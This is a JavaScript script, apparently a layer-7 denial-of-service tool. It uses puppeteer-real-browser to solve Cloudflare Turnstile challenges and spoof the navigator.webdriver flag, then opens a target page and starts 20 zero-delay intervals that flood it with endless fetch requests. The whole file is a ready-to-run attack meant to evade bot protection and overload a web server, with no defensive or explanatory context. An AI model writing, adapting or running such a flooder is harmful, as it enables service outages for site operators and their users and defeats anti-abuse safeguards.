import { connect } from "puppeteer-real-browser";

const { browser, page } = await connect({
	headless: false,
	customConfig: {
		chromePath: '/bin/chromium'
	},
	turnstile: true,
	connectOption: {},
	disableXvfb: false,
	ignoreAllFlags: false,
});

await page.evaluateOnNewDocument(() => {
	Object.defineProperty(navigator, 'webdriver', {
		get: () => false
	});
});

await page.goto("https://default.satellitelayer7.st/nginx_status");

if ((await page.title()) === 'Just a moment...') {
	await page.waitForNavigation();
}

await page.evaluate(() => {
	for (let i = 0; i < 20; i++) {
		setInterval(() => {
			fetch(document.location.href);
		});
	};
});
